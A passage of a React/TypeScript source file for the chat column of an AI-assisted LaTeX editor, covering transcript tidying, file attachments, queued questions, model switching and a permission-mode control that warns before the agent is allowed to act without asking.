import { Button } from "../ui/Button";
import { Kbd, Pressable, TextArea } from "../ui/controls";
import {
  lazy,
  memo,
  Suspense,
  useCallback,
  useEffect,
  useLayoutEffect,
  useMemo,
  useRef,
  useState,
  type ReactNode,
} from "react";
import { useDismiss } from "../useDismiss";
import { pick, useLocale, usePick, type Locale } from "../i18n";
import { verbFor, type CallState } from "./tool-verb";
import { createTwoFilesPatch } from "diff";
import Patch from "./Patch";
import Prose from "./prose";
// Fetched when somebody asks for it: most sessions never open a past
// conversation, and the list and its renderers should not ship ahead of that.
const PastConversation = lazy(() => import("./PastConversation"));
const ContextPanel = lazy(() => import("./ContextPanel"));
const SessionView = lazy(() => import("./SessionView"));
const HarnessTerminal = lazy(() => import("./HarnessTerminal"));
import { keep, recallText } from "../remember";
import { busiest, limitName, onSubscription } from "./session-words";
// The menus under the composer's chip and for a `/` prompt. They were
// fetched on first use to keep them out of the entry chunk, which cost
// 870 ms of nothing on screen at the first press (Q-062); this column is
// its own chunk now, fetched when a project opens, so they come with it.
import { ComposerMenu, PromptMenu } from "./ComposerMenus";
import { composerHeight } from "./composer-height";
import { ATTACHABLE, NX_PATH, hasThumbnail, iconFor, isAttachable } from "./file-kinds";
import { FileIcon } from "./FileIcon";
import {
  alreadyNamed,
  completed,
  matching,
  mergeSlashPrompts,
  slashHead,
  type PromptEntry,
} from "./slash-prompts";
import { shortRule } from "./short-rule";
import { welcome, welcomeActions } from "../welcome";
import { agentName } from "../agent-name";
import { foldTools, foldedSentence, type ShownItem, type ToolGroup } from "./tool-fold";
import {
  ChevronDownIcon, ChevronRightIcon, ClipIcon, CloseIcon, ContextIcon, GaugeIcon, HistoryIcon, PlusIcon,
  PageIcon, SectionsIcon, SendIcon, SlidersIcon,
} from "../ui/icons";
import { Chip, Meter } from "../ui/controls";
import { IconButton } from "../ui/Button";
import { ColumnHeader } from "./column-header";
import ConversationBar from "../lab/ConversationBar";
import { modeTitle } from "./mode-words";
import api, { type AgentSession } from "../api";
import {
  clearChat,
  firstChangedLine,
  get,
  markLive,
  markReverted,
  pushChat,
  resolvePermission,
  set,
  useStore,
  nextId,
  type ChatItem,
  type State,
} from "../store";

export type ChatHandle = {
  seed(text: string): void;
  /** Show what the agent reads, inside the column, aiming the file picker
   *  at a kind when one is named: the welcome's actions land here. */
  showReads(kind?: "style" | "voice"): void;
  /** Put the caret in the box.  The keyboard shortcut that opens the panel
   *  is only worth having if it leaves you ready to type. */
  focusComposer(): void;
};

/** Two kinds of noise the raw stream produces, removed before rendering:
 *  an `Edited main.tex` row immediately followed by the chip that says the
 *  same thing with a diff, and the same read repeated back to back. */
import { decisionWords } from "./tool-verb";
export { decisionWords };

export function tidy(items: ChatItem[]): ChatItem[] {
  const out: ChatItem[] = [];
  for (const item of items) {
    if (item.kind === "tool" && HIDDEN_TOOLS.has(item.name)) continue;
    const previous = out[out.length - 1];
    if (
      item.kind === "edit" &&
      previous?.kind === "tool" &&
      ["Edit", "MultiEdit", "Write"].includes(previous.name) &&
      previous.summary.endsWith(item.path)
    ) {
      out.pop();
    } else if (
      // Records collapse; questions never do. A turn at one of the quiet
      // positions writes a row for every action it took, and at the
      // quietest one that record is the only account of what was done, so
      // a run of forty identical `Allowed automatically` lines is both the
      // audit trail working and unreadable. Same tool, same decision, same
      // literal thing, consecutively, and it is one row with a count.
      //
      // An *undecided* card is a question, and two questions are not one
      // question whatever they have in common, so nothing collapses until
      // it has been answered.
      item.kind === "permission" &&
      previous?.kind === "permission" &&
      item.decision &&
      previous.decision === item.decision &&
      previous.tool === item.tool &&
      previous.detail === item.detail
    ) {
      out[out.length - 1] = {
        ...previous,
        repeats: (previous.repeats ?? 1) + 1,
      };
      continue;
    } else if (
      // A card and the call it is about are one event, and were drawn as
      // two rows saying the same command, one above the other. Worse than
      // the repetition: the tool row is written when the call arrives
      // rather than when it is permitted, and every verb is past tense, so
      // `Ran echo hello` sat above a card headed "Run a shell command"
      // and stayed there if the writer said no.
      //
      // Merged by the id the card now carries, not by adjacency, because
      // the pairing has to survive a reload rebuilding the panel from the
      // record.
      item.kind === "permission" &&
      item.toolId &&
      previous?.kind === "tool" &&
      previous.id === item.toolId
    ) {
      // The card is attached either way, because the row above needs it to
      // know which tense it may use. Only an *answered* card is folded
      // away: an open one is a question with four buttons on it, and a
      // question the writer cannot answer is worse than a repeated line.
      out[out.length - 1] = { ...previous, card: item };
      if (item.decision) continue;
    } else if (
      item.kind === "tool" &&
      previous?.kind === "tool" &&
      previous.name === item.name &&
      previous.summary === item.summary
    ) {
      out[out.length - 1] = {
        ...previous,
        repeats: (previous.repeats ?? 1) + 1,
        // Summed, not the first one's.  Fourteen reads collapsed into one
        // row should say what the fourteen cost, which is the number worth
        // knowing about a turn that spent a while looking things up.
        ms:
          previous.ms == null && item.ms == null
            ? undefined
            : (previous.ms ?? 0) + (item.ms ?? 0),
        ok: previous.ok !== false && item.ok !== false,
      };
      continue;
    }
    out.push(item);
  }
  return out;
}

/** A thing that goes with the next question: a file kept for the agent
 *  (`attachment`, by the path the attachment route handed back, with a
 *  data URL for a picture's thumbnail) or a file in the project the
 *  writer dragged from the tree (`project`, by its project path). */
type Held = { path: string; name: string; url: string; from: "attachment" | "project" };

/** A picture's chip thumbnail, as a data URL.
 *
 *  Not an object URL: the content policy's `img-src` allows `data:` and
 *  not `blob:`, so a `blob:` thumbnail drew as a broken image. Scaled down
 *  first, because a screenshot is megabytes and the chip is sixteen
 *  pixels; a picture the browser cannot decode into a bitmap, such as an
 *  SVG, is read whole instead. An empty string shows the kind's glyph.
 */
async function thumbnail(file: File): Promise<string> {
  try {
    const bitmap = await createImageBitmap(file, { resizeWidth: 64, resizeQuality: "medium" });
    const canvas = document.createElement("canvas");
    canvas.width = bitmap.width;
    canvas.height = bitmap.height;
    canvas.getContext("2d")?.drawImage(bitmap, 0, 0);
    bitmap.close();
    return canvas.toDataURL("image/png");
  } catch {
    return new Promise((resolve) => {
      const reader = new FileReader();
      reader.onload = () => resolve(typeof reader.result === "string" ? reader.result : "");
      reader.onerror = () => resolve("");
      reader.readAsDataURL(file);
    });
  }
}

export default function Chat({
  onShowEdit,
  onHoverEdit,
  onFold,
  onAddContext,
  onChangeAgent,
  headerTrailing,
  handleRef,
}: {
  onShowEdit: (path: string, line: number) => void;
  onHoverEdit: (path: string, range: [number, number] | null) => void;
  onFold?: () => void;
  /** The header's name opens the sheet that chooses the writing agent. */
  onChangeAgent?: () => void;
  onAddContext?: (kind: "style" | "voice" | "template") => void;
  /** Top-right theme/language controls mounted when Chat is the rightmost pane. */
  headerTrailing?: ReactNode;
  handleRef: (handle: ChatHandle) => void;
}) {
  const locale = useLocale();
  const t = usePick();
  const chat = useStore((s) => s.chat);
  // Collapsing repeated tool rows walks the whole transcript.  Streaming a
  // long answer re-renders this panel twenty times a second, and without
  // this it did that walk every time.
  const shown = useMemo(() => foldTools(tidy(chat)), [chat]);

  const thinking = useStore((s) => s.thinking);
  const selected = useStore((s) => s.selected);
  const blocked = useStore((s) => s.awaitingPermission);
  // What the agent is doing at this moment, read from the events rather
  // than guessed at.  This used to walk the whole transcript backwards on
  // every render, which is twenty walks a second while an answer streams,
  // and it could not tell a finished call from a running one because
  // nothing said a call had finished: a turn that spent twenty seconds in
  // one tool showed the same line throughout and read as a turn that had
  // stopped.
  const current = useStore((s) => s.activity);
  const activity = blocked
    ? t("等待确认", "Waiting")
    : !thinking
      ? ""
      : current
        ? current.kind === "tool"
          ? `${verbFor(current.name, locale === "zh-CN" ? "asking" : "done", locale)}${current.label ? ` ${shorten(current.label)}` : ""}`
          : current.label
        : t("正在思考", "Thinking");
  const agent = useStore((s) => s.agent);
  const provider = agent?.provider;
  const name = agentName(provider);
  const displayName = name === "the agent" ? t("助手", name) : name;
  const [draft, setDraft] = useState("");
  const stream = useRef<HTMLDivElement | null>(null);
  const composer = useRef<HTMLTextAreaElement | null>(null);
  const pinned = useRef(true);
  // The question *and* what was selected when it was asked: a queued
  // follow-up goes out after the current turn ends, by which time the
  // writer has usually selected something else or nothing at all.
  const queued = useRef<
    { text: string; selection: State["selected"]; attached: string[]; files: string[] }[]
  >([]);
  // A ref does not re-render, so the "yours will go next" line read a count
  // that only changed when something else happened to redraw the panel.
  const [queuedCount, setQueuedCount] = useState(0);
  const projectId = useStore((s) => s.projectId);
  const [usage, setUsage] = useState<Awaited<ReturnType<typeof api.usage>> | null>(null);
  /** The chip's word for the model in use. */
  const modelName =
    usage?.models?.find((entry) => entry.id === usage?.model)?.name ?? t("默认", "Default");
  /** The one menu under the chip: the model, and what the agent asks
   *  about. */
  const [menuOpen, setMenuOpen] = useState(false);
  const [confirmClear, setConfirmClear] = useState(false);
  /** Which of the column's three views is up: the conversation, the
   *  filed-away ones, or what the agent reads. */
  const [view, setView] = useState<"live" | "past" | "reads" | "session">("live");
  /** The Claude session behind the project: the foot's meters, the
   *  header's Remote mark and the Session view all read it. */
  const session = useStore((s) => s.session);
  const sessionButton = useRef<HTMLButtonElement | null>(null);
  const [readsFor, setReadsFor] = useState<"style" | "voice" | null>(null);
  const readsButton = useRef<HTMLButtonElement | null>(null);
  const menuRef = useRef<HTMLDivElement | null>(null);
  /** The chip, which the menu and the "all" confirmation give focus back to. */
  const modeButton = useRef<HTMLButtonElement | null>(null);
  // The two blocks that open *above* the composer.  They come before the
  // box in the DOM and their buttons come after it, so Tab from a trigger
  // walks away from the thing it just opened -- focus has to be moved by
  // hand, and given back when it closes.
  const confirmRef = useRef<HTMLDivElement | null>(null);
  const clearButton = useRef<HTMLButtonElement | null>(null);
  const keepButton = useRef<HTMLButtonElement | null>(null);
  // Every focus inside this panel is `preventScroll`, for the reason given
  // over `handleRef` below: the panel can be outside the shell when one of
  // these runs, and a focus that scrolls takes the whole window with it.
  const closeConfirm = useCallback(() => {
    setConfirmClear(false);
    clearButton.current?.focus({ preventScroll: true });
  }, []);
  useDismiss(confirmRef, confirmClear, closeConfirm, clearButton);
  useDismiss(
    menuRef,
    menuOpen,
    useCallback(() => setMenuOpen(false), []),
    modeButton,
  );
  const mode = useStore((s) => s.mode);
  // Only the Claude agent ever puts a card up, so only it is offered the
  // control: one on the others would promise a change that does not
  // happen.
  const [asks, setAsks] = useState(false);
  const [displayMode, setDisplayMode] = useState<"rendered" | "cli">(() =>
    recallText("nexttex.chatViewMode") === "cli" ? "cli" : "rendered",
  );
  const selectDisplayMode = useCallback((next: "rendered" | "cli") => {
    setDisplayMode(next);
    keep("nexttex.chatViewMode", next);
  }, []);
  const canUseCli = Boolean(
    projectId && (provider === "codex" || provider === "agy" || provider === "claude" || provider === "dsh"),
  );
  const showingCli = view === "live" && canUseCli && displayMode === "cli";
  /** Images waiting to go with the next question. Local state rather than
   *  the store, because nothing outside this panel needs them and they are
   *  gone the moment Send is pressed. `url` is a data URL for the
   *  thumbnail. */
  const [attached, setAttached] = useState<Held[]>([]);
  /** Something droppable is over the composer: the card lights as the
   *  tree does. A count, because entering the box inside the card leaves
   *  the card first. */
  const [dropping, setDropping] = useState(0);
  const [attaching, setAttaching] = useState(0);
  /** When the running turn started, or null. Set from `thinking` rather
   *  than from an event, because `turn_start` is not the only way a browser
   *  learns a turn is running: one that reconnects mid-turn finds out from
   *  `reconcile`, and a turn whose age started at that moment is a better
   *  answer than no age at all. */
  const [turnSince, setTurnSince] = useState<number | null>(null);
  const picker = useRef<HTMLInputElement | null>(null);
  // The position that asks about nothing is reached through a sentence, not
  // through a click. Held here rather than inside the popover because the
  // confirmation opens above the composer, in the same idiom as the
  // new-conversation question, and the popover closes on the way.
  const [confirmAll, setConfirmAll] = useState(false);
  const confirmAllRef = useRef<HTMLDivElement | null>(null);
  const keepAskingButton = useRef<HTMLButtonElement | null>(null);
  const closeConfirmAll = useCallback(() => {
    setConfirmAll(false);
    modeButton.current?.focus({ preventScroll: true });
  }, []);
  const chooseMode = async (chosen: "ask" | "project" | "all") => {
    if (!projectId) return;
    setMenuOpen(false);
    if (chosen === "all" && mode !== "all") {
      setConfirmAll(true);
      // Into the block and onto the safe half of it. The block opens
      // *above* the composer and its buttons come after the box in the
      // DOM, so Tab from the trigger walks away from the thing it just
      // opened; focus has to be moved by hand, and it goes to the answer
      // that keeps the fence up.
      window.setTimeout(
        () => keepAskingButton.current?.focus({ preventScroll: true }),
        0,
      );
      return;
    }
    setConfirmAll(false);
    try {
      await api.setMode(projectId, chosen);
      set({ mode: chosen });
    } catch (error: any) {
      set({ error: error.message });
    }
  };
  useDismiss(confirmAllRef, confirmAll, closeConfirmAll, modeButton);
  /** Switch the model this project's agent answers on. */
  const chooseModel = async (chosen: string) => {
    if (!projectId) return;
    setMenuOpen(false);
    try {
      const answer = await api.setModel(projectId, chosen);
      setUsage(await api.usage(projectId));
      // The client carries the model it was started with, so a change made
      // mid-answer is held back rather than applied -- applying it used to
      // close the transport the running turn was reading from, and that
      // turn then ended without ever saying so.  A control that appears to
      // do nothing is worse than one that explains itself.
      if (answer.deferred) {
        pushChat({
          kind: "notice",
          id: `model-${Date.now()}`,
          text: pick(
            "模型更改将在下一条提问生效，当前回复仍使用原模型完成。",
            "The model changes for your next question: this answer finishes on the one it started with.",
          ),
          tone: "plain",
        });
      }
    } catch (error: any) {
      set({ error: error.message });
    }
  };

  const [focusedComposer, setFocusedComposer] = useState(false);

  // A `/` at the start of the draft names a reusable prompt. The list is
  // fetched each time a draft turns into one, not on mount, because most
  // messages are not commands and because a prompt copied into the
  // project a moment ago should show as the project's. The menu is drawn
  // while the box has focus and the draft could still mean something;
  // Escape puts it away until the draft changes. A draft that is exactly
  // a prompt's name, as it is after Enter picked one, gets no menu, so the
  // next Enter sends it as typed and the server expands it.
  const slash = slashHead(draft) !== null;
  const [prompts, setPrompts] = useState<PromptEntry[]>([]);
  const [promptRow, setPromptRow] = useState(0);
  const [promptsAway, setPromptsAway] = useState(false);
  useEffect(() => {
    if (!slash || !projectId) return;
    let live = true;
    api
      .prompts(projectId)
      .then((answer) => {
        if (live) setPrompts(mergeSlashPrompts(answer.prompts, answer.commands ?? []));
      })
      .catch(() => undefined);
    return () => {
      live = false;
    };
  }, [slash, projectId, provider]);
  const offered = useMemo(
    () => (slash ? matching(draft, prompts) : []),
    [slash, draft, prompts],
  );
  const promptMenuOpen =
    focusedComposer &&
    !promptsAway &&
    offered.length > 0 &&
    !alreadyNamed(draft, offered);
  const promptChosen = Math.min(promptRow, Math.max(offered.length - 1, 0));
  const pickPrompt = (index: number) => {
    const prompt = offered[index];
    if (!prompt) return;
    setDraft(completed(prompt));
    setPromptRow(0);
    composer.current?.focus({ preventScroll: true });
  };

  // The session, once per project: what changes after that arrives as
  // events and on `done`. Asking also starts a session open to remote
  // control, since an open project is when it promised to be reachable.
  useEffect(() => {
    if (!projectId) return;
    let live = true;
    set({ session: null });
    api.agentSession(projectId).then((answer) => live && set({ session: answer })).catch(() => undefined);
    return () => {
      live = false;
    };
  }, [projectId]);

  // The tally follows the end of a turn, which is when it changes.
  useEffect(() => {
    if (!projectId || thinking) return;
    api
      .usage(projectId)
      .then((answer) => {
        setUsage(answer);
        // A reload has no other way to learn either of these.
        setAsks(!!answer.asks);
        set({ mode: answer.mode ?? (answer.auto ? "project" : "ask") });
      })
      .catch(() => undefined);
  }, [projectId, thinking]);

  // `preventScroll` on both, and this one is not a nicety.  Opening the
  // panel puts the caret in the composer 60ms later, and when the panel is
  // an overlay it is still sliding in from beyond the right edge at that
  // point -- so the box being focused is outside the shell.  A bare
  // `focus()` has the browser scroll it into view, the shell is a scroll
  // container even though its overflow is hidden, and the whole layout ends
  // up dragged left by the width of the panel: the file rail off the
  // screen, the editor's gutter clipped at x=0, and a band of bare ground
  // down the right where the panes no longer reach.
  useEffect(() => {
    handleRef({
      showReads: (kind?: "style" | "voice") => {
        setConfirmClear(false);
        setView("reads");
        if (kind) setReadsFor(kind);
      },
      seed: (text: string) => {
        setDraft(text);
        composer.current?.focus({ preventScroll: true });
      },
      focusComposer: () => composer.current?.focus({ preventScroll: true }),
    });
  }, [handleRef]);

  // Follow the stream only while the reader is already at the bottom.
  useEffect(() => {
    const element = stream.current;
    if (element && pinned.current) element.scrollTop = element.scrollHeight;
  }, [chat]);

  // And stay there when what is on screen grows for any other reason.
  // Opening a folded run of tool calls while a permission card waited
  // made the content above the card taller without changing the
  // conversation, so the effect above did not run and the card's last row,
  // Always and Deny, went behind the composer (Q-063).
  useEffect(() => {
    const element = stream.current;
    if (!element || typeof ResizeObserver === "undefined") return;
    const follow = new ResizeObserver(() => {
      if (pinned.current) element.scrollTop = element.scrollHeight;
    });
    for (const child of Array.from(element.children)) follow.observe(child);
    // The stream itself too: the composer growing as the writer types
    // makes the stream shorter without changing anything in it.
    follow.observe(element);
    return () => follow.disconnect();
  }, [chat, view]);

  /** Take files somebody pasted, dropped or picked: documents, pictures
   *  and text, the kinds in `ATTACHABLE`.
   *
   *  A paste is usually text, so a paste of something else is left alone
   *  quietly. A drop or a pick is meant, so a file that cannot go with a
   *  question is named in a notice rather than vanishing. The route keeps
   *  the list that refuses; this one only decides what to try.
   */
  const take = useCallback(
    async (files: File[], meant = true) => {
      const projectId = get().projectId;
      if (!projectId) return;
      const going = files.filter((file) => isAttachable(file.name));
      const left = files.filter((file) => !isAttachable(file.name));
      if (meant && left.length) {
        set({
          error: pick(
            `${left.map((file) => file.name).join("、")} 无法附加到提问中：助手仅支持文档、图片和文本文件。`,
            `${left.map((file) => file.name).join(", ")} cannot go with a question: the agent takes documents, pictures and text files.`,
          ),
        });
      }
      if (!going.length) return;
      setAttaching((count) => count + going.length);
      for (const file of going) {
        try {
          const kept = await api.attach(projectId, file);
          const url = hasThumbnail(file.name) ? await thumbnail(file) : "";
          setAttached((held) =>
            held.some((one) => one.path === kept.path)
              ? held
              : [...held, {
                  path: kept.path,
                  name: file.name || kept.name,
                  url,
                  from: "attachment",
                }],
          );
        } catch (error: any) {
          set({ error: error.message });
        } finally {
          setAttaching((count) => Math.max(0, count - 1));
        }
      }
    },
    [],
  );

  /** A file or folder dragged from the tree: pointed to by its project
   *  path, not copied. */
  const pointAt = useCallback((path: string) => {
    const name = path.slice(path.lastIndexOf("/") + 1) || path;
    setAttached((held) =>
      held.some((one) => one.from === "project" && one.path === path)
        ? held
        : [...held, { path, name, url: "", from: "project" }],
    );
  }, []);

  const drop = useCallback((path: string) => {
    setAttached((held) => held.filter((one) => one.path !== path));
  }, []);

  // A drag that ends anywhere, or is called off, leaves the card unlit:
  // a leave the card never heard would otherwise keep it lit.
  useEffect(() => {
    const done = () => setDropping(0);
    window.addEventListener("drop", done);
    window.addEventListener("dragend", done);
    return () => {
      window.removeEventListener("drop", done);
      window.removeEventListener("dragend", done);
    };
  }, []);

  /** Whether a drag carries something the composer takes: files from the
   *  desktop, or a row from the tree. Only the types are readable while
   *  dragging, so this is all that can be asked before the drop. */
  const carries = (event: React.DragEvent) => {
    const types = Array.from(event.dataTransfer.types);
    return types.includes("Files") || types.includes(NX_PATH);
  };

  const send = async () => {
    const text = draft.trim();
    const projectId = get().projectId;
    if (!text || !projectId) return;
    // Taken now rather than when the turn actually starts: a queued
    // question goes later, and by then the writer has usually clicked
    // somewhere else and the selection they meant is gone.
    const held = get().selected;
    const images = attached.filter((one) => one.from === "attachment").map((one) => one.path);
    const files = attached.filter((one) => one.from === "project").map((one) => one.path);
    setDraft("");
    setAttached([]);
    // Marked pending, so `turn_start` recognises it as this tab's own and
    // does not add a second. Every other tab has none and pushes one.
    pushChat({ kind: "user", id: nextId(), text, at: Date.now(), pending: true });
    pinned.current = true;
    // Read from the store, not from this render's closure.  Pressing Enter
    // in the gap between the server's `done` and React re-rendering queued
    // the message -- into a ref, so nothing re-rendered, so the effect that
    // drains the queue never fired again and it sat there for good, looking
    // sent.
    if (get().thinking) {
      // A follow-up thought arrives while Claude is still answering the
      // last one.  Hold it and send it when the turn ends, rather than
      // refusing it and making the writer remember to ask again.
      queued.current.push({ text, selection: held, attached: images, files });
      setQueuedCount(queued.current.length);
      return;
    }
    try {
      await api.ask(projectId, text, held, images, files, get().activeConversationId);
    } catch (error: any) {
      // Put it back in the box rather than losing what they typed.
      setDraft(text);
      set({ error: error.message });
    }
  };

  useEffect(() => {
    setTurnSince(thinking ? Date.now() : null);
  }, [thinking]);

  // Whatever was said while Claude was talking goes now.
  useEffect(() => {
    if (thinking || !projectId || !queued.current.length) return;
    const next = queued.current.shift();
    setQueuedCount(queued.current.length);
    if (next) {
      api.ask(projectId, next.text, next.selection, next.attached, next.files, get().activeConversationId).catch((error: any) => {
        set({ error: error.message });
      });
    }
  }, [thinking, projectId]);

  // The composer's box grows with what is typed, the card up to half the
  // column, and then scrolls (`composer-height.ts`). Measured before
  // paint so a keystroke never shows the box a line short, and again
  // when the column is resized, which changes both the cap and the
  // wrapping.
  const fitComposer = useCallback(() => {
    const box = composer.current;
    const card = box?.closest<HTMLElement>(".nx-composer");
    const pane = box?.closest<HTMLElement>('[data-testid="chat"]');
    if (!box || !card || !pane) return;
    box.style.height = "auto";
    const floor = box.offsetHeight;
    const rest = card.offsetHeight - floor;
    const { height, scrolls } = composerHeight(box.scrollHeight, rest, pane.clientHeight, floor);
    box.style.height = `${height}px`;
    box.style.overflowY = scrolls ? "auto" : "hidden";
  }, []);
  useLayoutEffect(fitComposer, [fitComposer, draft, attached.length, attaching, selected, view]);
  useEffect(() => {
    const pane = composer.current?.closest<HTMLElement>('[data-testid="chat"]');
    if (!pane || typeof ResizeObserver === "undefined") return;
    const refit = new ResizeObserver(() => fitComposer());
    refit.observe(pane);
    return () => refit.disconnect();
  }, [fitComposer, view]);

  // `break-words` reaches every row the column draws, the writer's own
  // card, a notice, a permission's headline: a pasted URL or a path made
  // of underscores breaks at the column's edge instead of running past it.
  return (
    <div className="flex h-full min-h-0 flex-col break-words bg-surface-2" data-testid="chat">
      {view === "live" ? (
        <ColumnHeader
          title={displayName}
          testid="chat-header"
          onTitle={onChangeAgent}
          titleLabel={t(`当前协作助手：${displayName}。点击切换。`, `Writing with ${name}. Change it.`)}
          onFold={onFold}
          trailing={headerTrailing}
          onClick={(event) => {
            // The whole row folds the column, as a pane header does, but a
            // press on one of its controls is that control's.
            if (!onFold) return;
            if ((event.target as HTMLElement).closest("button, select, input")) return;
            onFold();
          }}
        >
          {thinking || blocked ? (
            <span className="nx-column-work" data-testid="working" aria-live="polite">
              <span className={`nx-working ${blocked ? "bg-warn" : "bg-pen"}`} />
              <span className="min-w-0 truncate" title={activity}>{activity}</span>
              <Elapsed since={blocked ? null : current?.since ?? null} />
              {/* The turn's own age, as distinct from the age of whatever
                  it is doing this second, parenthesised so the pair reads
                  as one thing rather than two competing counters. */}
              {turnSince && !blocked ? <Elapsed since={turnSince} parenthesised turn /> : null}
            </span>
          ) : null}
          {/* The state, always on screen, as distinct from the control,
              which is under the composer. A lowered fence that survives a
              restart has to be visible without opening anything, and it
              says which of the two quiet positions it is in. One click
              steps back one position. */}
          {session?.available && session.remote?.enabled && ["connecting", "connected"].includes(session.remote.state) ? (
            <span
              className="nx-column-remote"
              data-testid="remote-mark"
              data-state={session.remote.state}
              title={
                session.remote.state === "connected"
                  ? t("可通过 claude.ai 和其他 Claude Code 会话访问", "Reachable from claude.ai and your other Claude Code sessions")
                  : t("正在连接到 claude.ai", "Connecting to claude.ai")
              }
            >
              <i aria-hidden="true" />
              <span className="nx-column-remote-word">{t("远程", "Remote")}</span>
            </span>
          ) : null}
          {mode !== "ask" ? (
            <Pressable
              className="nx-column-auto"
              data-testid="auto-chip"
              title={
                mode === "all"
                  ? t(
                      "当前所有操作均不再询问，包括写入项目外文件。点击切回对项目外操作和联网请求进行询问。",
                      "Nothing is being asked about, not even a write outside this project. Click to go back to asking about those.",
                    )
                  : t(
                      "项目内操作自动执行；写入项目外文件及访问互联网仍会询问。点击切回全部先询问。",
                      "The work runs without asking. A write outside the project and anything reaching the internet are still asked about. Click to start asking about everything.",
                    )
              }
              onClick={() => chooseMode(mode === "all" ? "project" : "ask")}
            >
              {modeTitle(mode, locale)}
            </Pressable>
          ) : null}
          {/* Only when the activity line is not there: two flex-1 siblings
              split the slack, and the one line saying what the agent is
              doing clipped at half the room it had. */}
          {thinking || blocked ? null : <span className="min-w-0 flex-1" />}
          {thinking ? (
            <Button
              variant="quiet"
              data-testid="stop"
              // The key is on the button rather than only in a shortcut
              // table, because Stop is the one control somebody reaches
              // for in a hurry and a shortcut nobody knows about is not one.
              title={t("停止当前轮次 (Escape)", "Stop this turn (Escape)")}
              onClick={() => {
                const projectId = get().projectId;
                if (projectId) api.interrupt(projectId).catch(() => undefined);
              }}
            >
              {t("停止", "Stop")}
            </Button>
          ) : null}
          {/* New conversation sits in the composer's tools row, where the
              writing happens (item 1.5); what it files away is here. */}
          <IconButton
            label={t("历史对话", "Past conversations")}
            title={t("查看已归档的历史对话", "Read a conversation that was filed away")}
            data-testid="past-open"
            onClick={() => {
              setConfirmClear(false);
              setView("past");
            }}
          >
            <HistoryIcon />
          </IconButton>
          <IconButton
            ref={readsButton}
            label={t(`${displayName} 的上下文`, `What ${name} reads`)}
            title={t("查看记忆、模板、写作风格与可复用提示词", "The memory, the template, the writing voice and the reusable prompts")}
            data-testid="context-open"
            onClick={() => {
              setConfirmClear(false);
              setView("reads");
            }}
          >
            <ContextIcon />
          </IconButton>
          {session?.available ? (
            <IconButton
              ref={sessionButton}
              label={t("当前会话", "This session")}
              title={t("查看会话名称、远程控制、上下文占用与套餐额度", "The session's name, remote control, how full it is and the plan's limits")}
              data-testid="session-open"
              onClick={() => {
                setConfirmClear(false);
                setView("session");
              }}
            >
              <GaugeIcon />
            </IconButton>
          ) : null}
        </ColumnHeader>
      ) : null}

      {view === "past" ? (
        <Suspense fallback={null}>
          <PastConversation
            onBack={() => setView("live")}
            onFold={onFold}
            headerTrailing={headerTrailing}
            usage={usage}
            provider={provider}
          />
        </Suspense>
      ) : null}
      {view === "session" ? (
        <Suspense fallback={null}>
          <SessionView
            onBack={() => {
              setView("live");
              window.setTimeout(() => sessionButton.current?.focus({ preventScroll: true }), 0);
            }}
            onFold={onFold}
            headerTrailing={headerTrailing}
            usage={usage}
          />
        </Suspense>
      ) : null}
      {view === "reads" ? (
        <>
          <ColumnHeader
            title={t(`${displayName} 的上下文`, `What ${name} reads`)}
            onBack={() => {
              setView("live");
              window.setTimeout(() => readsButton.current?.focus({ preventScroll: true }), 0);
            }}
            backTestid="reads-back"
            onFold={onFold}
            trailing={headerTrailing}
          />
          <Suspense fallback={null}>
            <ContextPanel openFor={readsFor} onHandled={() => setReadsFor(null)} />
          </Suspense>
        </>
      ) : null}
      {view === "live" && canUseCli ? (
        <div className="nx-chat-mode-bar">
          <div className="nx-chat-mode-switch" role="group" aria-label={t("显示模式", "Display mode")}>
            <Pressable
              type="button"
              className="nx-chat-mode-btn"
              data-testid="chat-mode-rendered"
              data-active={!showingCli || undefined}
              aria-pressed={!showingCli}
              onClick={() => selectDisplayMode("rendered")}
            >
              {t("渲染视图", "Rendered")}
            </Pressable>
            <Pressable
              type="button"
              className="nx-chat-mode-btn"
              data-testid="chat-mode-cli"
              data-active={showingCli || undefined}
              aria-pressed={showingCli}
              onClick={() => selectDisplayMode("cli")}
            >
              CLI
            </Pressable>
          </div>
        </div>
      ) : null}
      {view === "live" && showingCli && projectId && provider ? (
        <Suspense
          fallback={
            <div className="p-3 t-meta text-ink-3">{t("正在启动 CLI…", "Starting CLI…")}</div>
          }
        >
          <HarnessTerminal
            key={`${projectId}:${provider}`}
            fill
            wsPath={`/api/projects/${encodeURIComponent(projectId)}/agent/cli?provider=${encodeURIComponent(provider)}`}
            title={`${displayName} CLI`}
            testid="chat-cli-terminal"
          />
        </Suspense>
      ) : null}
      {view === "live" && !showingCli ? (
      <>
      {projectId ? <ConversationBar projectId={projectId} /> : null}

      <div
        ref={stream}
        data-testid="chat-stream"
        className="min-h-0 flex-1 overflow-auto px-2.5 py-3"
        onScroll={(event) => {
          const element = event.currentTarget;
          pinned.current =
            element.scrollHeight - element.scrollTop - element.clientHeight < 40;
        }}
      >
        {chat.length === 0 ? (
          <div className="nx-arrive flex">
            <div className="nx-turn min-w-0 flex-1">
              <span className="sr-only">{displayName}</span>
              <div className="t-prose text-ink">
                <Prose text={welcome(name, provider !== "openai", locale)} />
              </div>
              {/* The three things that most improve the help, as cards on
                  the first surface: each names what it adds and why. */}
              <div className="mt-1 flex flex-col gap-1.5">
                {welcomeActions(locale).map((action) => (
                  <Pressable
                    key={action.kind}
                    className="nx-welcome-card"
                    onClick={() => onAddContext?.(action.kind)}
                  >
                    <b>{action.label}</b>
                    <span>{action.detail}</span>
                  </Pressable>
                ))}
              </div>
            </div>
          </div>
        ) : null}
        <div className="flex flex-col gap-5">
          {shown.map((item) => (
            <Item
              key={item.id}
              item={item}
              onShowEdit={onShowEdit}
              onHoverEdit={onHoverEdit}
            />
          ))}
        </div>
      </div>

      <div className="shrink-0 px-3 pb-2.5 pt-2">
        {/* Turning the fence off entirely is answered in place above the
            composer, in the same idiom as the new-conversation question and
            for the same reason: the sentence needs room, and this app has
            no modals. Three sentences, because the risk has three parts and
            summarising it into one would be the kind of warning people
            learn to dismiss. Said once, on the way in, and never again.

            The safe button takes focus, and it is the one that keeps the
            two remaining cards. */}
        {confirmAll ? (
          <div
            ref={confirmAllRef}
            id="nx-all-confirm"
            role="group"
            aria-label={t("关闭所有操作询问", "Stop asking about anything")}
            className="nx-confirm !mt-0 mb-2 !bg-surface"
          >
            <p className="t-meta text-ink">
              {t(
                "所有操作都不再询问。助手将可以在项目外部写入文件、运行任意命令并访问互联网，且不再弹出确认卡片。",
                "Nothing will ask. The agent will be able to write outside this project, run any command and reach the internet, with no card.",
              )}
            </p>
